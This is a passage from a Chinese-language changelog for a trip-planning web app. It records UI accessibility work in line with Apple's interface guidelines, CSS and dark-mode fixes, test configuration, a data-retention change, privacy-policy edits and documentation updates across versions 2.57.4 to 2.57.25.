- **Apple HIG W14 下拉刷新 — per-view soft-refetch 契約（不再整頁 reload）**：新 `RefreshContext`（`useRegisterRefresh` / `useRefreshRunner`）—— 目前顯示的頁面登記自己的資料 refetch，下拉刷新時就地重抓、捲動位置保留、不閃白；沒登記的頁面 fall back 回 `location.reload()`（零回歸）。`usePullToRefresh` 改支援 async `onRefresh`（await 讓 spinner 撐到資料回來）+ 回傳 `failed`；AppShell 下拉失敗顯示「更新失敗，請再下拉重試」小 pill。`PoiFavoritesPage` 首個接上 soft-refetch（不翻 loading skeleton、保留舊清單）。既有觸控 input-guard（touch 起於輸入欄不觸發，防沖掉編輯中備註）保留。離線回饋沿用既有 `ServerStatusBanner`（sticky 斷線橫幅 + 自動重試）。新增 7 個測試（refetch 呼叫 / unmount 清除 / 無 Provider fallback / wiring source-lock）。

## [2.57.25] - 2026-07-24

### Added
- **Apple HIG W9 Day selector — 地圖 day strip 補鍵盤 + active tab 置中**：抽出共用 hook `useDayStripNav`（水平 day strip 的 active-tab 置中捲入 + ArrowLeft/Right roving 鍵盤 + 移焦），`DayNav`（行程明細）與 `MapPage`（地圖）兩處共用，行為不漂移。地圖 `.tp-map-day-tabs` 原本只有捲動、缺鍵盤與置中；現在切 Day 時 active tab 捲入置中、方向鍵可在「總覽 + 各 Day」間走（含邊界不繞回）。tab 加 `map-day-*` testid 供置中/移焦定位。hook 對 `Element.scrollTo` 缺失（jsdom/舊瀏覽器）做防禦。新增 7 個測試（roving 邊界 + DayNav/MapPage wiring source-lock）。

## [2.57.24] - 2026-07-24

### Added
- **Apple HIG W6 行程選擇器 — a11y checkmark + 長清單搜尋 + 聊天草稿分行程**：`TripTitleSwitcher`（Chat/Map/Trips 共用標題即切換器）每列改 `role="menuitemradio"` + `aria-checked`，目前行程列加 accent checkmark SVG，VoiceOver 讀得出「已選取」（原本只有底色/字色變化 SR 讀不出）。行程 >8 筆時 dropdown 頂顯 scoped 搜尋框（本地 filter title/name/countries/id，非頁面內容搜尋、不與 W7 page-level 守衛衝突）。ChatPage 切換行程時用 `draftsRef` 保存各行程未送出的聊天草稿（切回原行程還原），避免切換遺失輸入。新增 3 個渲染測試（checkmark/aria-checked、短清單無搜尋框、長清單顯搜尋框且 filter）+ 既有 9 測試全綠。

## [2.57.23] - 2026-07-24

### Added
- **Apple HIG W13 拖拉排序 a11y — ⋯ menu「上移一格 / 下移一格」**：不靠拖曳的替代排序（VoiceOver/TalkBack 觸控無法模擬拖曳）。TimelineRail 停留卡 ⋯ menu「安排」組新增上移/下移（首列無上移、末列無下移），與拖曳共用抽出的 `applyReorder`（optimistic override → `/entries/batch` PATCH → 車程重算 → 失敗 revert），行為一致不漂移。真瀏覽器驗證：中間景點下移一格 → DOM 順序 idx1→idx2、batch PATCH 生效。既有拖曳回歸 31 測試全綠。

## [2.57.22] - 2026-07-24

### Added
- **Apple HIG W7 搜尋 source-lock guard**：`page-scoped-search-guard.test.ts` 鎖住地圖/全域地圖/聊天/帳號/帳號 sheet 不含 page-level 搜尋 UI（搜尋只在清單頂 + 加 POI scoped task；現況已合規，防未來漂移）。

### Changed
- **Apple HIG W4r 色彩剩餘（W4 audit 6 bug 出清）**：G9 ShareLinkModal 30+ 寫死 hex → 既有語意 token（fill 態走 `--color-accent-fill`+`--color-accent-foreground`、tonal 態走 `--color-accent-subtle`/`-text`），dark mode 由 `body.dark` token 覆寫自動生效（不改字級/容器，那是 W11）；G10 座標 chip `.tp-travel-pill-stale` 加 `--color-border-control` 描邊，dark 底可讀性一致。

## [2.57.21] - 2026-07-24

### Changed
- **Apple HIG W12 刪除政策 — 破壞性 ConfirmModal 預設焦點改安全鈕**：`ConfirmModal` 開啟時焦點從破壞（刪除）鈕改為安全（取消）鈕（HIG「破壞性動作預設聚焦安全選項」P1-1）—— keyboard user 開刪除確認後按 Enter 不再直接刪除。單一共用元件，19 個呼叫點一次生效。真瀏覽器驗證：開景點刪除 → 焦點落「取消」、Escape 關閉不刪。

### Removed
- **死路由清除（W12：無 undo／不提供 restore UI）**：移除 `functions/api/poi-favorites/[id]/restore.ts`（前端從未串接）+ 其整合測試 + `UNDO_EXPIRED` 錯誤碼（`_errors.ts` / `api.ts` 共 3 處）。soft-delete `deleted_at` tombstone 保留（重新收藏 dedupe 用）。backend-task doc 標 SUPERSEDED。

### Added
- **Apple HIG 合規計畫落地 master**：`docs/plans/apple-hig-compliance/{spec.md,tickets.md}`（原僅在未合併分支，多票引用作驗收依據）；取代 docs PR #1121。

## [2.57.20] - 2026-07-23

### Added
- **Apple HIG 合規 W1 — IA foundation + 帳號 Account sheet**（`feat/hig-foundation`；計畫見 `docs/plans/apple-hig-compliance/`）：
  - **底部 nav 5→4-tab**（聊天/行程/地圖/收藏），帳號移出 tab；`AccountCircle` 30×30→**44pt** tap target（HIG）。順帶修正 code 既有矛盾（2026-07-21 誤把帳號加回第 5 tab）。
  - **帳號 Account sheet**：header 圓圈（手機）／sidebar 左下 chip（桌機）→ 開**覆蓋當前頁**的 sheet（自有 nav stack、子頁留 sheet 內、關閉回原頁原狀態、deep-link 全頁 fallback）。`SheetModeContext` + `AppShell` 單一 choke point 抑制 shell（0 per-page 改動）＋ `AccountModalRoutes` render-prop 原地包 route table 注入 location。
  - **tab reselect**：點已在該 branch 根的 tab → 內容捲頂（找實際 inner scroller）。
  - **per-branch Navigation Stack**：切 tab 返回續原工作（輕量 location-memory 記每 branch 最後完整 URL，非 keep-alive → 無 4 頁／地圖常駐 perf 負擔）。

### Changed
- **W0 governance**：Apple HIG 定為 **UI/UX 上位 SoT**（`DESIGN.md` 衍生、須對齊；mockup 流程退役）；解除 `/browse`-only 限制（Chrome MCP 亦可）。
- **W4 色彩（4/6 audit bug）**：`--color-info` 從柔褐 accent 獨立為 iOS systemBlue（G14）；dark `--color-destructive` 提亮可辨識 #FF6B52（G11）；toast elevated surface 綁 `body.dark` 非 OS media（G12）；ChatPage 錯誤 banner 幽靈 `--color-error*` token → 真 `--color-destructive*`（G8）。

## [2.57.18] - 2026-07-23

### Changed
- **收斂 `DESIGN.md` SoT 內部矛盾**（HIG 落差地圖 wayfinder #1110 的 P0 規範層；
  純文件、不改 code/行為，owner 逐項裁決）：
  - **時間 popup**：「必走全頁」判準寫過頭，收窄為「多步驟 day picker 流程」，
    inline 起訖時間 chip（`.tp-rail-time-chip` portal popup）明列為例外 —— 原本
    `:161` 核可、`:677` 禁止的直接衝突消除。
  - **ShareLinkModal**：認定為欠債（違反「>3 欄位含 select/segment/toggle 必走全頁」），
    標「已知違規待改全頁」，不追認為核可的 modal 例外。
  - **`modal:false`**：更正描述 —— `useSheetBehavior` 支援此參數但 `OperationShell`
    實際沒接（自己手寫 scroll 管理），是設計意圖非已實作。
  - **導覽改寫 5-tab**（含帳號）：手機 header 帳號圓圈標退場（與帳號 tab 重複、僅
    30×30）；code 移除另開 PR。
  - **手機堆疊層級**：原本只規範桌機，補齊手機層級語意（‹/✕ 同目的地待收斂）。
  - **捲動隱藏 nav**：三處過期規範改「常駐不隱藏」（owner 2026-07-20/21 決策，
    scroll-direction 邏輯已於 `AppShell.tsx:232` 移除）。
  - **TitleBar 第二層**：標與 `StackPanelHeader` 的分界（操作面板不走舊的 form 全頁）。
  - focus ring（補 `box-shadow: var(--shadow-ring)` 要求 + 誤刪紀錄）與 dark-mode
    不冗餘規則從 css-hig-discipline spec 遷入 Accessibility / Color 段。

### Removed
- **歸檔 `openspec/specs/css-hig-discipline` spec**（改為 tombstone）—— 指定的守護
  測試 `tests/unit/css-hig.test.js`、引用的 `css/shared.css`、規則的 target token
  （`--overlay` / `--text-on-accent`）**全都不存在**，守護測試消失後規則悄悄漂走
  （focus-ring 在 `8ead450b` 被違反、無人擋下）。7 條規則逐條查現況：1/4 搬進
  `DESIGN.md`（有驗證），2/3/5/6/7 丟棄（token 不存在 / DESIGN.md 已覆蓋 / 自我
  證偽）；tombstone 記錄各規則去向、通過 `openspec validate`。

## [2.57.17] - 2026-07-23

### Added
- **`CONTEXT.md`（領域詞彙 / ubiquitous language）** —— agent 與人在 issue、重構提案、
  測試名稱裡都用同一組詞。收錄行程結構（trip/day/entry/segment）、POI 與正選
  （`sort_order=1`）／備選、協作（permission/companion/request）、稽核（**`audit_log`
  與 `auth_audit_log` 是兩張不同的表**），外加「**已退場的名字**」對照表（`trip_pois`
  / `saved_pois` / `trip_ideas` / `trip_entries.title` / `mode_source` / `owner_email`
  / `pois.photos`）。詞彙以本機 D1 實際 36 張表核對，非從 migration 檔推測。
- **`CONTEXT.md` 的「介面與互動」段** —— code 裡 `modal` 50 檔、`sheet` 43 檔、
  `panel` 38 檔混用，`DESIGN.md:255` 同一段就寫了「右欄 sheet ＝ 操作面板」「L2 modal」。
  按**角色**（非版面位置）定名：操作面板／行程 sheet／bottom sheet／對話框／行內警示／
  堆疊層級，各帶 `_Avoid_`。位置命名（第三欄）在手機不成立 —— 桌機預設兩欄，只有行程
  與地圖情境才三欄。版面本身仍歸 `DESIGN.md`。
- **`docs/adr/0001-0006`（架構決策記錄）** —— `ARCHITECTURE.md` 原本的 Key Architectural
  Decisions 散文清單搬成每條一檔（可個別標 `superseded`，散文清單做不到），該段改為索引表。
- **`docs/agents/`** —— `/setup-matt-pocock-skills` 產出：`issue-tracker.md`（GitHub Issues
  + `gh` CLI，含 `/wayfinder` 的 map / child ticket / blocking 操作定義）、`triage-labels.md`
  （五角色用預設名，`wontfix` 沿用既有）、`domain.md`（single-context）。CLAUDE.md 加
  `## Agent skills` 區塊指向三者。GitHub 也建了 4 個 triage label + 5 個 wayfinder label。

### Changed
- **`tests/unit/architecture-key-decisions.test.ts` 跟著搬遷改寫** —— 決策本體移出後，
  原測試會退化成「守一張連結表」：它的斷言剛好因索引列含關鍵字而通過，卻不再守決策本體。
  改為雙向鎖：索引連結必須指向真實存在的 ADR、每個 ADR 都要被索引到（防孤兒）、關鍵決策
  （V2 OAuth / Google Maps / OCC / multi-POI）必須在 **ADR 檔內**、每個 ADR 要有 Status 欄。
  已做負向驗證（拿掉一份 ADR 會紅 2 條，放回全綠）——不留結構上無法失敗的空測。

### Removed
- **ADR-0001「D1 vs PostgreSQL」** —— owner 指出 PostgreSQL 從未使用，查證屬實：
  `package.json` 無相關依賴、`src|functions|scripts` 零引用、`git -S'postgres'` 只命中
  文件 commit。原文的對照是稻草人；在 Cloudflare Pages 上用 D1 是平台預設，不構成決策。
  剩餘 6 條升序重編號。

## [2.57.16] - 2026-07-22

### Changed
- **retention sweep 統一 60 天**（item-4，owner 2026-07-22）—— `auth-cleanup.js`：
  - **`audit_log` 新增 60 天保留**（第 10 條）：`DELETE FROM audit_log WHERE
    created_at < datetime('now', '-60 days')`。行程變更稽核（`trip_id` / `action`
    / `diff_json` / `snapshot`）過去無保留、無界成長，舊 diff/snapshot 含行程自由文
    PII。`created_at` 有 `idx_audit_time` 索引（0071），走索引不全表掃。
    ⚠️ owner 接受 rollback（`rollback.ts` 讀 `audit_log`）只回溯 60 天。
  - **`auth_audit_log` 由 30 天放寬到 60 天**。
  - `api_logs` 維持 60 天（不變）。
  - 憑證修復（`.env.local` 的 `CLOUDFLARE_API_TOKEN`，本機 config、不在 git）後已
    實跑驗證：cron 不再 no-op，一次性清 backlog（api_logs 9572 / auth_audit_log 236
    / oauth_models 216 / pois_search_cache 55 等）。

## [2.57.15] - 2026-07-22

### Fixed
- **unit 測試套件限制為 2 個 worker**（`npm test` → `vitest run --maxWorkers=2`）——
  v2.57.12 一次加進 21 支測試後，測試套件推過了機器的並行度上限，滿載時會有測試撞
  timeout。實測（同一台、同一 commit）：預設並行度 `1 failed | 461 passed`
  （`privacy-page.test.tsx` 撞 5s test timeout，單獨重跑 1.98 秒 22 tests 全綠，
  純負載型 flaky）；`--maxWorkers=2` 則 `462 passed / 4020 tests` 全綠，且耗時
  289.87s 比預設的 294.70s **還略快** —— 並行度已過甜蜜點，多開 worker 只是互搶資源。
  CI runner 通常比本機弱，不設上限在 CI 紅的風險更高。
  - 這是權宜不是根本解。沒調高 `hookTimeout`（那等於把訊號關掉）。根本解是共用一份
    已 migrate 的 D1 快照，屬獨立工程。
  - `vitest.config.api.mts` 早已有 `maxWorkers: 1`，但只管 api 套件、管不到 unit。
  - `test:all` 同步改為 `npm test && npm run test:api`（原本是自己再寫一次 `vitest run`，
    會繞過 `--maxWorkers=2`）。並行度上限現在只有一個真相來源。CI（`ci.yml`）跑的是
    `npm test` + `npm run test:api`，本來就沒走 `test:all`。

## [2.57.14] - 2026-07-22

### Fixed
- **手寫的 liquid glass 在 Chrome 上從來沒生效過**（owner 回報「day tab 透明度太高」，
  查下去發現的真根因）—— `css/tokens.css` 裡 5 處手寫玻璃都成對寫了
  `backdrop-filter` + `-webkit-backdrop-filter`，lightningcss 判定重複而去重，
  **留下的是 `-webkit-` 那條**，Chrome computed 因此是 `none`。
  - prod 實測證據：`getComputedStyle('.tp-map-day-tabs').backdropFilter === "none"`，
    而 `SCOPED_STYLES` 注入的 `.tp-global-bottom-nav` 是 `"blur(28px) saturate(1.9)"`。
    差別不在寫法（兩處寫法一模一樣），在有沒有經過建置器 —— component 的
    `SCOPED_STYLES` 是 runtime 注入的 `<style>`，逃過去重。
  - 受影響：`.tp-bottom-nav`、`.tp-page-bottom-bar`、`.tp-map-day-tabs`、TitleBar ×2。
  - 修法：移除手寫前綴，交給 lightningcss 依 browserslist（`last 2 Chrome versions`）
    自己產生。建置產物已驗證兩條都正確輸出。
  - day tab 的疊字是這個 bug 最先被看見的地方（頂端 sticky、內容從下方流過）。
    blur 真的生效後，0.42/0.52 的低 tint 就完全讀得清 —— 那也才是 iOS HIG 說的玻璃
    （低 tint + 強模糊），所以 tint 維持與底部 tab 同一組 `--tabbar-*`，不另開 token。
- **桌機中欄 TitleBar 下方露出一條深色**（owner 回報 #2）—— `.tp-stack-mid` 先前
  **只是個沒有任何規則的 marker class**，elevation 只上在最內層的 TripPage，
  TitleBar 到 portal 內容之間那段直接透出 `.app-shell` 的 base。補上 `--color-secondary`
  + `min-height: 100%`。
- **第三欄 header 與中欄 TitleBar 不等高**（owner 回報 #3）—— `.trip-sheet-header`
  （地圖 / 聊天 tab 那條）仍用 padding 撐高，實測 68px vs TitleBar 的 64px。
  v2.57.12 只把 `.tp-stack-head` 改吃 `--titlebar-h`，漏了這個。三個 header 現在同源。
- **行程筆記的日期選單被卡片裁掉**（owner 回報 #4）—— `.tp-notes-section` 的
  `overflow: hidden`（用來裁 head hover 背景的圓角）連 `.tp-date-popover`
  （`position: absolute`）一起裁；`z-index: 1100` 對 overflow clipping 無效。
  改為不裁，圓角責任下放給唯一需要它的子元素。
  - 第二層（preview 實測補的）：popover 底部仍會超出 `.app-shell-sheet` 可視區
    （量到 71px）。那層是 `overflow: auto` 捲得到，但要使用者自己捲才看得到月底 ——
    「無法看到全部日期」這句抱怨還沒被完全滿足。`TripDatePicker` 開啟時補
    `scrollIntoView({ block: 'nearest' })`：`nearest` 的語意正是「已經看得到就不要動」，
    空間夠時完全不會多捲、不搶使用者的捲動位置。
    （姊妹元件 `TripTimePicker` 的 popover 是 portal 到 body，不受祖先 `overflow`
    影響，本來就沒這個問題，不需同步修。）
- **關閉第三欄面板時中欄會先閃一下別的畫面**（owner 回報 #5）—— 關閉是 navigate 到
  `/trips?selected=:id`，此時清單還沒載入（`myIds === null`），`effectiveSelectedId`
  的 `visibleTrips.some(...)` 必為 false → fallback 成 null → 中欄空一拍才把行程放回來；
  清單多筆時甚至會先命中別的行程。改為清單載入完成前直接信任 URL，真的不可見的
  由既有的 URL 正規化 effect 在載入後修正。
- **已登入者進首頁會閃一下行銷頁**（owner 回報 #6）—— `LandingPage` 寫的是
  `if (user)`，而 `useCurrentUser` 的載入中狀態是 `undefined`（falsy），所以 loading
  期間會落到 render 整頁行銷內容，等 userinfo 回來才轉址。新增 `src/lib/authHint.ts`：
  用 localStorage 記一個「上次是否已登入」的布林旗標，讓首次 paint 就能決定。
  存的不是憑證也不是身分資料，授權一律仍以 userinfo 為準。
- **登出後第一次進首頁會被彈到登入頁**（`/cso --diff` 抓到的自引入 bug）——
  `AccountPage` 與 `SessionsPage` 兩個登出點都沒清 authHint，舊旗標會把使用者
  轉去 `/trips` 再被 `useRequireAuth` 踢回 `/login`。兩處都補上清除。

### Changed
- **地圖模式的 Google POI 卡置中**（owner 2026-07-22）—— `.map-page-google-poi-slot`
  是 `max-width: 420px` 的單張 block 卡，沒有 auto margin 會貼左。加 `margin-inline: auto`。
  旁邊那排行程 POI 卡維持刻意的靠左橫向捲動（owner 先前「夠寬靠左」），不受影響。

## [2.57.12] - 2026-07-22

### Added
- **地圖點選 Google 原生 POI → POI 卡**（map-poi-tap，mockup `2026-07-21-google-poi-tap-card.html`
  待簽核）—— 桌機/手機地圖點 Google 地圖上的原生店家圖示 → 底部浮出 `GooglePoiCard`
  （店名／地址／「在 Google 地圖開啟」另開新分頁），對齊 Flutter `onPoiClicked`。
  與行程 entry 卡互斥（點自己的 stop 會清掉 Google POI 卡）。
  - Place Details 成本：每次點約 $17/1000（owner 核可）。

### Changed
- **桌機第三欄 followups**（shell-panel-fixes，mockup `2026-07-21-third-column-followups.html`
  待簽核）—— 第三欄 header 高度對齊第二欄、sidebar 材質等六項桌機 shell 修正。

### Fixed
- **底部「帳號」tab 缺 icon**（`nav-account`）—— `Icon.tsx` 補上該圖示；加
  `nav-items-icons-exist.test.ts` 鎖住「nav item icon 名稱都存在」（型別擋不住
  字串查表靜默降級）。
- **tp-team QA 抓到並修的 6 個回歸**（整合分支 6 維度審查 + 對抗式驗證，8 CONFIRMED 去重）：
  - **[HIGH] 桌機開/關第三欄操作面板後中欄捲動跳回頂端** —— `TripPage` 單例化後
    `.app-shell-main` 換新 DOM、scrollTop 歸零，但 `initialScrollDone` latch 擋死初始
    捲動 effect。改為監看 `portalNode` 變更補還原 + `rememberScroll` listener 重綁新容器。
  - **[HIGH] 桌機 sticky map 開/關面板後消失** —— sheet portal（`#trip-sheet-portal`）用
    mount-once `getElementById`，單例不 remount → host 換掉後指向脫離節點/卡 null。
    改為 `portalNode` 納入 lookup deps 重查。
  - **[MED] 地圖 POI 卡開關後 entry scroll-spy 失效** —— `MapPage` 的 IntersectionObserver
    與 scroll-into-view effect 漏 `selectedGooglePoi` dep（observer 卡舊脫離節點）。
  - **[MED] `TripActionsMenu` CSS 漂移** —— 宣稱「純搬移」卻改了 letter-spacing
    （0.12→0.04em）與 padding（退回非 4pt-grid），還原 master 原值。
  - **[MED] `?selected` 指向不可見行程時中欄/header 發散** —— 中欄顯示 X、header 操作 Y；
    `TripsListPage` 正規化 URL 對齊 `effectiveSelectedId`。
  - **[LOW] `useGoogleMap` map click listener stale-closure** —— 現呼叫端穩定無實害，
    改用 latest-callback ref 防未來 inline callback 靜默失效。
- 新增 `tests/e2e/trip-stack-scroll-sheet.spec.js` 鎖兩個 HIGH（捲動保持 + sheet 重接）。

## [2.57.11] - 2026-07-22

### Fixed
- **Sentry noise：過濾 `beacon.min.js` 第三方腳本噪音**（daily-check issue
  7623792814，`TypeError: t.entries.at is not a function`）—— 該檔名不存在於
  本專案任何 bundle（`dist/`、`package.json`、`src/` 全查無），是瀏覽器擴充
  功能（廣告攔截／隱私工具常見的 web-vitals 上報腳本）在 `/privacy` 頁注入
  丟出的錯誤，0 user 影響。沿用既有 `SW_REGISTER_FILE_RE` 的 frame-based
  noise filter 同一模式。

### Security
- **`npm audit fix`** —— 修 `brace-expansion`（high, DoS）與 `dompurify`
  （low, custom-element sanitize bypass）。皆為 transitive 依賴，`package.json`
  版本範圍未變。

## [2.57.10] - 2026-07-21

### Changed
- **共編設定／AI 健檢／行程筆記改為桌機第三欄面板**（owner 2026-07-21 交辦，
  mockup 已簽核）—— 三條路由納入既有的 `TripStackLayout` + `OperationShell`
  機制，與 2026-07-18 簽核的 6 條操作面板同一套架構。
  - **沒有另做 query-param 方案**：既有機制已驗證、已有 6 條路由在用，
    多一套面板機制只會讓兩邊都要維護。
  - 手機維持整頁導航不變（手機沒有第三欄）。
- **`TripStackLayout` 中欄補上 TitleBar** —— 這才是 owner 反映「第二欄 header
  消失」的**真正原因**：該中欄先前**完全沒有 TitleBar**（2026-07-19 的刻意決定）。
  標題取自已在 context 的 `TripContext`，不額外打 API。9 條 stack 路由全部受惠。
- **第三欄面板套用 tertiary elevation**（`.app-shell-sheet`）—— 深色下
  `#1C1C1E`（shell）→ `#2C2C2E`（內容欄）→ `#3A3A3C`（面板），三欄才讀得出層次。

### Known limitations
- 從 `/trips?selected=X` 進入仍會切換頂層路由 → `TripPage` 重掛載。
  **不會硬重整、header 全程可見**，但有一次資料重抓 —— 與既有 6 條路由行為一致。
- 既有的 6 個操作面板尚未套用 tertiary elevation（範圍決定，可後續補齊）。

## [2.57.9] - 2026-07-21

### Fixed
- **深色模式行程頁一片近黑**（owner：「桌機行程功能黑色太多」）——
  `.trip-content` 補上 `--color-secondary` 表面。
  - **用 browse 對 prod 實測而非從 CSS 推論**（前兩次推論都錯了）：行程頁有
    **16,091k px² 的透明面積**壓在單一 `.app-shell` 的 `#1C1C1E` 上 ——
    整個內容區沒有自己的表面，全糊成一塊。
  - 相對地 `/trips` 的 `.tp-trips-shell` 早就用 `--color-secondary`
    （實測 `#2C2C2E`，1093k），所以那頁沒有這個問題。
  - 修法不是發明新規則，是**補上這個 app 自己已有的做法**。Apple HIG 的深色
    模式靠 elevation 分層（`#1C1C1E` → `#2C2C2E` → `#3A3A3C`），不是把亮色反過來。

### Removed
- **無 consumer 的 `--color-sidebar-*` token 組** —— `DesktopSidebar` 早已改用
  `color-mix(--color-background)` + `backdrop-filter` 走主 app token 自動
  light/dark adapt（見該檔第 23 行註明）。其中深色的 `#0F0B08` 比 base
  `#1C1C1E` 還暗，留著只會誤導下一個人以為側欄該是近黑色。

## [2.57.8] - 2026-07-21

### Security
- **隱私權政策去識別化 —— 移除會指路給攻擊者的實作細節**（owner：「太詳細了
  怕會遭受攻擊」）。揭露粒度改為「接收方**類別**、目的、跨境與否、你的權利」，
  那才是法規要求的；「哪一家廠商、什麼架構、什麼演算法、哪張表存明文」不是
  法規要求，卻等於把攻擊面攤開。
  - 移除「經由我們自行維運的一台主機，再透過 Gmail 的郵件伺服器寄出」——
    直接指出有非商用託管的目標。
  - 移除「防濫用的流量限制紀錄…這部分是明文」—— 直接指出明文 IP 存在哪。
  - 廠商名（Cloudflare / Google / Sentry / Open-Meteo / Telegram）改為類別
    敘述；密碼雜湊演算法（PBKDF2-SHA256）改為「加鹽的單向雜湊」。
  - 揭露**完整度不變**：跨境傳輸、錯誤回報存於美國、共編邀請會把受邀者
    email 交給郵件服務，這些該講的都還在。
  - 測試同步改為鎖「類別涵蓋度」，並**新增一條反向斷言**擋住實作細節重新混入。

### Removed
- **隱私權政策的「既有帳號沿用」段落** —— owner 確認系統尚未上線、現有帳號
  全是測試帳號。沒有真實使用者就沒有沿用可言，留著反而會讓讀者以為有一批
  真實帳號被代為推定同意，那是比不揭露更糟的不實陳述。
  （migration 0090 的回填標記仍在，對象只有測試帳號；
   `migrations/rollback/0090_*` 備妥，正式上線前若要清乾淨可用。）

## [2.57.7] - 2026-07-21

### Performance
- **EditEntryPage 開啟延遲 1392ms → ~1054ms（省 24%）** —— 三段串行的 API
  waterfall 縮成兩段。prod 實測中位數（5 次）：
  `/entries/:eid` 448ms → `/days` 338ms → `/days/:num` 606ms。
  - `/days` 只需要 `tripId`，本來就不必等 entry 回來，卻被 effect 開頭的
    `if (!entry) return` 卡住。改成掛載即抓、與 entry 並行。
  - **`/days/:num` 無法省**：它除了 master/alternates（entry 端點的回應已有）
    之外，還提供 `extractSiblingCoords` 需要的鄰近停留點座標與前一個 entry
    的標題 —— 兩者都要整天的 timeline。要再往下砍就得讓某支端點同時回
    entry + 當天 context，屬另一個層級的 API 設計，未納入本次。
  - 後端不用改：`/trips/:id/entries/:eid` 早已回 `master` / `alternates` /
    `entry_pois_version`（`fetchEntryPoisByEntries`）。

## [2.57.6] - 2026-07-21

### Fixed
- **手機底部 tab 遮住頁面內容導致點不到**（v2.57.5 造成的回歸，master CI e2e 紅）——
  tab 從 4 個變 5 個後膠囊變寬，`TripNotesPage` 底部的手風琴被蓋住，
  mobile-chrome / mobile-safari 點擊逾時。
  - v2.56.6 讓功能頁「全版鋪到底」的前提是 tab **全透明**；v2.57.4 材質回歸
    （0.42 tint + blur 28px）後那個前提就不成立了 —— 底下的內容是真的被遮住。
  - 與 `AppShell` 註解記載的兩次舊事故同型：容器雖 `pointer-events: none`，
    但**按鈕本身吃事件**，tab 一多覆蓋面積就變大。
  - ⚠️ 我上次只跑了 `--project=chromium`（桌機）就推，**沒跑 mobile**。
    這次補跑 mobile 全套（45 passed / 6 skipped）。

### Changed
- **隱私權政策的刪除帳號段落補齊商店審核要求的四項** ——
  無法登入／已移除 App 時的申請管道（從註冊信箱來信）、身分核對方式
  （來信地址須與註冊地址一致，否則任何人都能來信刪別人的帳號）、
  預計處理時間（7 個工作天）、刪除與保留範圍。

### Docs
- **更正過度延伸的 Google Play 宣稱** —— 先前寫「Google Play 要求建立帳號時
  取得個資條款同意」是錯的。Google Play 強制的是隱私權政策連結、Data Safety
  表單揭露，以及蒐集敏感／非預期資料時的明確揭露與同意，**並非通用的註冊
  勾選同意**。實際依據是 Tripline 自身的產品／法務決策，並已落成後端 API 契約
  （`/api/oauth/signup` 缺 `privacyConsent` 回 400）。
- **帳號刪除補上 Apple 要求** —— 先前文件只寫 Google Play。Apple 同樣要求
  支援建立帳號的 app 必須能**在 app 內發起刪除**，只寫 Google Play 會讓
  iOS 版同樣過不了審。

## [2.57.5] - 2026-07-21

### Changed
- **TripsListPage 的行程切換也改為標題+chevron** —— v2.57.4 只換了 ChatPage /
  MapPage，漏了這頁，而它正是 owner 截圖看到的那頁。
- **header、day tab、底部 tab 統一為同一套 liquid glass** —— 先前三者各用各的：
  header 是 `--color-background 80%` + blur(14px)、day tab 是
  `--color-secondary 88%` + blur(14px)、底部 tab 才是新的 `--tabbar-*`
  （0.42 + blur 28px + saturate 190%）。同一個畫面出現三種玻璃，看起來不像
  同一個系統。三處全部收斂到 `--tabbar-*`。
- **底部 tab 補第五個「帳號」** —— 手機右上角的帳號圓圈移除後，帳號一度沒有
  任何入口。底部列本來就是手機的主要導覽，帳號放這裡比藏在 header 角落合理。

### Removed
- **底部 tab 的捲動隱藏** —— owner 兩次要求常駐（7/20「保持常駐 滾動不隱藏」、
  7/21「下捲動不要讓 function tab 消失」）。連帶移除一個 per-scroll handler。

### Docs
- `docs/api/flutter-store-readiness.md` 追加 2026-07-21 的變更同步：行程清單
  資料來源（**不可用 `/api/trips`**）、既有行程已改不公開、同意沿用標記、
  UI 形制變更、隱私權深連錨點。

## [2.57.4] - 2026-07-21

### Changed
- **標題即行程切換器**（owner 2026-07-21：「移除切換行程 icon，改為點下行程名稱
  後切換，行程名稱後面接一個 V 符號」）—— 新增
  `src/components/shell/TripTitleSwitcher.tsx`。
  - 原本 TitleBar 右側有一顆 `⇄ ▾` 圖示按鈕，與標題分離：使用者要先認出那顆
    圖示才知道能換行程，而標題本身明明就是最自然的入口。改成標題自己是按鈕、
    後面掛 chevron，對齊 iOS 上「標題帶 ⌄ = 可切換」的既有慣例。
  - chevron 用 SVG 而非「▾」字元 —— 字元的字級與基線隨字體變動，跨平台對不齊。
  - **只有一個行程時渲染純文字**，不給可點的假象。
  - 同時取代 ChatPage / MapPage 兩份重複的 dropdown markup 與 outside-click
    邏輯；MapPage 連帶清掉已成死碼的 `tripMenuOpen` / `tripMenuRef` 與其
    document 監聽器。

### Fixed
- **行程名稱顯示為 tripId**（owner 回報「行程名稱都不見」「我看是沒改變」）——
  v2.57.3 只修了 3 處，還有 4 個頁面是壞的。
  - `ChatPage` / `GlobalMapPage` / `MapPage` / `TripsListPage` 用的是**雙抓**：
    `/my-trips` 只拿「我有權限的 id 集合」，而 `name` / `countries` / `dayCount`
    這些**要顯示的資料**來自 `/trips?all=1`。後者需要 `ops:trips:read`
    service-token scope，一般使用者拿不到 → 靜默降級成 published-only →
    行程改為不公開後 metadata 全空。
  - `TripsListPage:864` 的 `map.get(id) ?? { tripId: id, name: id }` 於是把
    tripId 當成名稱顯示，這就是畫面上看到的現象。
  - 四頁全部改為**單抓 `/my-trips`** —— 那支本來就帶
    `name/title/countries/totalDays/startDate/endDate/memberCount`，
    第二支 API 從一開始就是多餘的（每頁少一次往返）。
  - ⚠️ 第一輪只看到這些頁「有呼叫 `/my-trips`」就判定沒問題，沒去看它們拿那支
    **做什麼**。有呼叫 ≠ 用它的資料。

### Changed
- **底部 tab 膠囊恢復玻璃材質**（owner 2026-07-21：「沒有玻璃化效果，變成全透明」）——
  這個地方來回三次，記錄每一次的原因免得再繞：
  1. 原本 `--color-glass-nav` 是 `color-mix(--color-background 92%, transparent)`，
     92% 奶油疊奶油頁 → owner 7/20 反映「像實心白條」；
  2. 於是 v2.56.6 把材質**整個刪成 `transparent`**，icon 靠陰影自撐 → 沒有材質；
  3. 曾提案 `rgba(255,255,255,0.80)`，owner 判斷「會造成白底」。正確 ——
     80% 白在奶油頁上仍是白帶，只是換個顏色重演第 1 次。

  問題從來不是「要不要玻璃」，是 **tint 的不透明度**：tint 一高，
  `backdrop-filter` 就沒有表現空間，材質退化成實心色板。
  改採 iOS HIG 的組合：**低 tint（0.42）+ 強模糊（28px）+ 高飽和度（190%）**，
  底下的內容真的透出來並被放大彩度，才讀作玻璃。用中性白而非 `color-mix`
  取頁面底色 —— 後者正是第一次被反映的 cream-on-cream。
  附 `prefers-reduced-transparency` / `prefers-contrast` / `@supports not
  (backdrop-filter)` 三種降級（低 alpha 少了模糊會變成看不見的浮片）。
